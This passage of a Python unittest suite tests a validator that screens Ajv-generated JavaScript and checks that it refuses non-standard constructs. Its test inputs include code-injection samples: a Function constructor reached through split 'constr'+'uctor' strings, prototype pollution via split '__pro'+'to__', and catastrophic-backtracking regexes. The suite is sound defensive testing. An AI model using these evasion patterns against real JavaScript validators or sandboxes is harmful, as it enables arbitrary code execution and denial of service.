            "const schema28 = 1; schema28 = null;", "const err0 = 1; err0++;", "const err0 = 1; --err0;", "const err0 = 1; err0 += 1;", "const err0 = 1; err0 ||= 1;",
            "const err0 = 1, err1 = 2; err1 = 3;", "let err0 = 1, err1 = 2; const err2 = 3; err2 = err0;", "for(const key0 of Object.keys(data)){ key0 = 1; }",
            "export const requestValidators = 1; requestValidators = 2;",
        )))
        for code in (
            "let err0 = 1; err0 = 2; err0++; --err0; err0 += 1;",
            "var err0 = 1; err0 = 2;",
            "let err0 = 1, err1 = 2; err1 = 3; const err2 = 3; err0 = err2;",
            "const err0 = {a: 1}, err1 = 2; let err2; err2 = err1;",
        ):
            with self.subTest(code=code):
                self.assertEqual(self.verdict(code), [])

    def test_a_paren_that_starts_a_statement_or_follows_a_closer_is_refused_ajv_never_calls_the_result_of_an_expression(self):
        paren = self.PAREN
        self.refuses((
            (self.SIG.replace("){}", "){\n  return true;\n}") + "(schema28);", (paren,)),
            (self.SIG + "(schema28);", (paren,)),
            ("let err0; if(err0){}(err0);", (paren,)),
            ("let err0; if(err0){}\n(err0);", (paren,)),
            ("let err0; err0 = isNaN(data)(1);", (paren,)),
            ("let err0; err0 = (isNaN)(data);", (paren,)),
            ("let err0; err0 = data1[err0](1);", (paren, self.BRACKET)),
            ("let err0; err0 = {}(1);", (paren,)),
            ("let err0; err0 = 1;(err0);", (paren,)),
            ("let err0; err0 = 1; {(err0);}", (paren,)),
            ("(isNaN)(data);", (paren,)),
            ("  \n (data);", (paren,)),
        ))
        for code in ("let err0; err0 = isNaN(data) && isFinite(data1);", "let err0; if(err0){ err0 = (1); } for(let i0=0; i0<err0; i0++){}"):
            with self.subTest(code=code):
                self.assertEqual([p for p in self.verdict(code) if paren in p], [])

    def test_a_hostile_file_with_hundreds_of_thousands_of_problems_is_reported_whole(self):
        for code in ("a[" * 200_000, "a[k];" * 130_000, "let err0; err0 = " + "[a][" * 100_000):
            with self.subTest(code=code[:12]):
                self.assertGreaterEqual(len([p for p in self.verdict(code) if self.BRACKET in p]), 100_000)

    STRUCTURE_KEY = "an object literal key followed by"
    STRUCTURE_ENTRY = "an object literal entry that is not a key"
    STRUCTURE_BRACE = "a { after"

    def test_s_p2_1_object_literals_a_brace_is_a_block_or_an_object_literal_an_entry_is_key_value_or_a_shorthand_key(self):
        key, entry = self.STRUCTURE_KEY, self.STRUCTURE_ENTRY
        call = ' const err1 = err0.x(err0.x, "constr" + "uctor"); export const err2 = err1("return 6 * 7")();'
        self.refuses((
            (f'const err0 = {{ ["x"](data0, i0) {{ return data0[i0]; }} }};{call}', (entry,)),
            (f'const err0 = {{ "x"(data0, i0) {{ return data0[i0]; }} }};{call}', (key,)),
            ("const err0 = { 1(data0, i0) { return data0[i0]; } };", (key,)),
            ('const err0 = { if(data0, i0) { return data0[i0]; } }; const err1 = err0.if(err0.if, "constr" + "uctor"); export const err2 = err1("return 6 * 7")();', (key,)),
            ('const err0 = { for(data0, i0) { return data0[i0]; } }; const err1 = err0.for(err0.for, "constr" + "uctor"); export const err2 = err1("return 6 * 7")();', (key,)),
            (f'const err0 = {{ *"x"(data0, i0) {{ return data0[i0]; }} }};{call}', (entry,)),
            ('const err0 = { ["x"](data0, i0) { return data0[i0]; } }; const err1 = { "y"(props0, props1) { Object.assign(props0, props1); } }; err1.y(err0.x({}, "__pro" + "to__"), { polluted: true });', (entry,)),
            ('const err1 = { "y"(props0, props1) { Object.assign(props0, props1); } }; err1.y(err0.x({}, "__pro" + "to__"), { polluted: true });', (key,)),
        ))

    def test_s_p2_2a_a_dollar_is_a_name_character_wherever_a_name_is_scanned(self):
        self.refuses((
            ("err0.$pwn = 1;", (self.MEMBER_ASSIGN,)), ("err0.a$b = 2;", (self.MEMBER_ASSIGN,)), ("err0.$pwn++;", (self.STEP,)), ("++err0.$pwn;", (self.STEP,)),
            ("data.$pwn = 1;", (self.MEMBER_ASSIGN,)), ("data.$ = 1;", (self.MEMBER_ASSIGN,)), ("let err0; err0 = Object.$x;", ("is not a built-in member Ajv writes",)),
            ("let err0; err0 = Object.keys$(data);", ("is not a built-in member Ajv writes",)), ("$const err0 = 1;", (self.IDENT,)),
        ))

    def test_s_p2_2b_regexp_is_written_exactly_new_regexp_with_one_space(self):
        newp, regexp = "new before anything other than RegExp", "RegExp used other than as new RegExp(...)"
        self.refuses((
            ('const err0 = new  RegExp("(a+)+$", "g");', (newp, regexp)),
            ('const err0 = new RegExp ("(b+)+$", "i");', (newp, regexp)),
            ('const err0 = new\nRegExp("(c+)+$", "g");', (newp,)),
            ('const err0 = new\tRegExp("(c+)+$", "g");', (newp,)),
            ('const err0 = RegExp("(d+)+$", "g");', (regexp,)),
        ))
        self.assertEqual([p for p in self.verdict('let err0; err0 = new RegExp("^a$", "u"); err0 = "RegExp new RegExp(";') if "RegExp" in p], [])

    def test_s_p3_1_a_name_colon_in_a_block_or_after_else_is_a_label_and_only_an_object_key_is_a_key(self):
        label, ident, brace = self.LABEL, self.IDENT, self.STRUCTURE_BRACE
        self.refuses((
            ("if (err0) { err1: break err1; }", (label,)),
            ("let err0; if(err0){} else err2: break err2;", (label,)),
            ("else err2: break err2;", (label,)),
            ("let err0; if(err0){ arbitraryUnlistedName: err0 = 2; }", (label,)),
            ("{ arbitraryUnlistedName: err0 = 2; }", (ident, brace)),
            ("let err0; err0 = 1;\narbitraryUnlistedName: err0 = 2;", (label,)),
            ("let err0; err0 = {a: arbitraryUnlistedName};", (ident,)),
        ))
        self.assertEqual(self.verdict('let err0; err0 = {instancePath: 1, schemaPath: "#", params: {limit: 1}}; err0 = err0 ? 1 : 2;'), [])

    def test_the_sweep_of_every_other_way_to_make_a_callable_or_to_mistake_a_brace_for_a_block_or_an_object(self):
        key, entry, brace, label, sig = self.STRUCTURE_KEY, self.STRUCTURE_ENTRY, self.STRUCTURE_BRACE, self.LABEL, self.SIGNATURE
        self.refuses((
            ("const err0 = class {};", (brace,)), ("const err0 = class extends err1 { err2() {} };", (self.IDENT,)),
            ("const err0 = { get err1() { return 1; } };", (key,)), ("const err0 = { set err1(err2) {} };", (key,)), ("const err0 = { async err1() {} };", (key,)),
            ("const err0 = { *err1() {} };", (entry,)), ("const err0 = async function validate1(data) {};", (sig,)), ("function* validate1(data){}", (sig,)),
            ("const err0 = { err1: () => 1 };", ("an arrow function",)), ("const err0 = { err1: err2 => 1 };", ("an arrow function",)),
            ("const err0 = { err1: function(data0){ return data0; } };", (sig,)),
            ("let err0; err0 = 1\n{ err1: err0 = 2; }", (brace,)), ("let err0; if(err0){ return\n{ err1: err0 = 2; } }", (brace,)),
            ("let err0; if(err0){ case err0: err0 = 2; }", (label,)), ("let err0; if(err0){ default: err0 = 2; }", (label,)),
            ("let err0; do { err0 = 2; } while(err0);", (brace,)), ("let err0; { err0 = 2; }", (brace,)), ("let err0; err0 = 1; { err0 = 2; }", (brace,)),
            ("let err0; while(err0){ err0 = 2; }", (brace,)), ("let err0; switch(err0){ case err0: }", (brace,)), ("try { } catch (err0) { }", (brace,)),
            ("let err0; with(err0){ }", (brace,)), ("let err0; err0 = isNaN({a: 1});", (brace,)), ("let err0; err0 = {...err0};", (entry,)),
            ("let err0; err0 = {[err0]: 1};", (entry,)), ("let err0; err0 = {1(){}};", (key,)), ("let err0; err0 = 1\nif(err0){ err0 = 2; }", (brace,)),
            ("let err0; err0 = { a: 1", ("a bracket that is never closed",)), ("let err0; err0 = 1 }", ("closes nothing, or the wrong bracket",)),
        ))
        for code in (
            "let err0; err0 = {}; err0 = {get: 1, set: 2}; err0 = err0 ? 1 : {a: 1}; err0 = err0 || {};",
            "let err0; if(err0){ err0 = 2; } else if(err0){ err0 = 3; } else { err0 = 4; } if(err0) err0 = 5; for(const key0 of Object.keys(data)){ err0 = 1; }",
            self.SIG.replace("){}", "){\n  let err0 = 1;\n  if(err0){ err0 = 2; }\n  return true;\n}"),
        ):
            with self.subTest(code=code):
                self.assertEqual(self.verdict(code), [])

    def test_the_structure_scan_is_linear_400000_characters_of_nested_objects_keys_blocks_parens_and_ternaries(self):
        n = 400_000
        inputs = (
            "let err0; err0 = " + "{a:" * (n // 3), "let err0; err0 = {" + "a:1," * (n // 4) + "}", "let err0; " + "if(err0){ err0 = 1; } else " * (n // 28) + "{ err0 = 2; }",
            "let err0; err0 = " + "(" * n, "let err0; err0 = " + "err0 ? 1 : " * (n // 10) + "2",
        )
        for text in inputs:
            with self.subTest(text=text[:30]):
                started = time.perf_counter()
                self.assertIsInstance(self.verdict(text), list)
                took = time.perf_counter() - started
                self.assertLess(took, 8.0, f"{took * 1000:.0f} ms")

    def test_a_matcher_and_the_counter_beside_it_agree_every_builtin_call_is_written_exactly_as_ajv_writes_it(self):
        fine = 'const func0 = Object.prototype.hasOwnProperty; let err0; err0 = func0.call(data, "a") && Array.isArray(data1) && Array.isArray(data) && isNaN(data) && isFinite(data1);'
        self.assertEqual(self.verdict(fine), [])
        for code in (
            "let err0; err0 = Object.prototype.hasOwnProperty;", "const  func0 = Object.prototype.hasOwnProperty;", "const func0 =  Object.prototype.hasOwnProperty;",
            'const func0 = Object.prototype.hasOwnProperty ;\nlet err0; err0 = func0 .call(data, "a");', 'const func0 = Object.prototype.hasOwnProperty; let err0; err0 = func0.call (data, "a");',
            'const func0 = Object.prototype.hasOwnProperty; let err0; err0 = func0.call(data, "a" );', "let err0; err0 = isNaN (data);", "let err0; err0 = isNaN( data);",
            "let err0; err0 = isFinite(data, 1);", "let err0; err0 = Object.keys (data);", "let err0; err0 = Array.isArray(data1 );", "let err0; err0 = func63 (data);",
        ):
            with self.subTest(code=code):
                self.assertNotEqual(self.verdict(code), [])

    def test_the_member_scan_is_linear_100000_segments_take_a_fraction_of_a_second_not_a_minute(self):
        n = 100_000
        inputs = (
            "let err0; err0 = data" + ".a" * n + ";", "data" + ".a" * n + " = 1;", "err0 = data" + "[err0" * (n // 2), "data" + "[0]" * n + " = 1;",
            "schema1" + ".oneOf[0]" * n + " = 1;", "(data).x.y " * (n // 10), "a: " * (n // 3), "x = " + "\u00aa" * n,
            "let err0; err0 = " + "{a:" * (n // 3), "{a:" * (n // 3) + "1" + "}" * (n // 3),
            "let err0 = 1; " + "err0 = Object.prototype.hasOwnProperty; " * (n // 40), "let err0 = 1; " + 'err0 = new RegExp("a", "u"); ' * (n // 30),
        )
        for text in inputs:
            started = time.perf_counter()
            self.assertIsInstance(self.verdict(text), list)
            took = time.perf_counter() - started
            self.assertLess(took, 5.0, f"{text[:30]!r}: {took * 1000:.0f} ms")


if __name__ == "__main__":
    unittest.main()
